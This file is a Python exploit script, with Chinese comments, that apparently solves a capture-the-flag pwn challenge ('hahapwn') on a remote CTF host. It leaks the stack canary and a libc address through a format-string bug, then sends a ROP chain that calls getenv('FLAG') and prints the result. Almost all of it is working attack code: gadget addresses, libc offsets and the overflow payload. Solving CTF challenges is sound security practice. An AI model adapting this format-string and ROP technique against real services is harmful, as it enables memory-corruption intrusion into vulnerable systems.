#!/usr/bin/env python3
"""hahapwn 远程打靶 —— 格式化字符串泄漏 + getenv("FLAG")->puts 读环境变量真实 flag
远程 libc = libc6_2.23-0ubuntu11.3_amd64（注意 open/read/write 比附件 11.2 各 +0x40）
用法: python getenv_flag.py （host/ip 改成环境给的 access_url）
"""
import socket, ssl, struct, time

host = "o7vetiooirb4s5kj7ysq4fhbem.env.ctf2.wetolink.com"  # 环境每次不同
ip = "117.21.200.176"
port = 9997

def p64(x): return struct.pack("<Q", x)
def u64(b): return struct.unpack("<Q", b.ljust(8, b"\x00"))[0]

def connect():
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    return ctx.wrap_socket(socket.create_connection((ip, port), timeout=20), server_hostname=host)

def recv_until(s, m, t=10):
    d = b""; s.settimeout(t)
    while m not in d:
        try: x = s.recv(1)
        except: break
        if not x: break
        d += x
    return d

pop_rdi  = 0x400943
puts_plt = 0x4005b0
puts_got = 0x601018

OFF_PUTS   = 0x6f6a0
OFF_GETENV = 0x39780
GAD_MOV_RDI_RAX_CALL_RCX = 0x87824   # mov rsi,rbx; mov rdi,rax; call rcx (add bl,al 无害)
GAD_POP_RCX_RBX_RBP_R12  = 0x10203b  # pop rcx; pop rbx; pop rbp; pop r12; ret

s = connect()
recv_until(s, b"name?")
fmt = b"%27$p|%28$p|%9$s|"
s.sendall(fmt + b"A" * (24 - len(fmt)) + p64(puts_got) + b"\n")

data = recv_until(s, b"What can we help you?")
body = data.split(b"Hello \n", 1)[1]
i1 = body.find(b"|"); canary = int(body[:i1], 16)
i2 = body.find(b"|", i1 + 1); rbp_main = int(body[i1+1:i2], 16)
puts = u64(body[i2+1:i2+7])
libc_base = puts - OFF_PUTS
getenv = libc_base + OFF_GETENV
g_mov = libc_base + GAD_MOV_RDI_RAX_CALL_RCX
g_pop = libc_base + GAD_POP_RCX_RBX_RBP_R12
buf2 = rbp_main - 0xc0

rop  = b"FLAG\x00"
rop += b"A" * (0x68 - len(rop))
rop += p64(canary) + p64(0)
rop += p64(pop_rdi) + p64(buf2)          # getenv("FLAG")
rop += p64(getenv)
rop += p64(g_pop) + p64(puts_plt) + p64(0) + p64(0) + p64(0)  # rcx=puts
rop += p64(g_mov)                        # puts(rax)

s.sendall(rop)
time.sleep(1.0)
s.settimeout(3)
out = b""
try:
    while True:
        d = s.recv(1)
        if not d: break
        out += d
except Exception:
    pass
print(out.decode("latin-1"))
s.close()
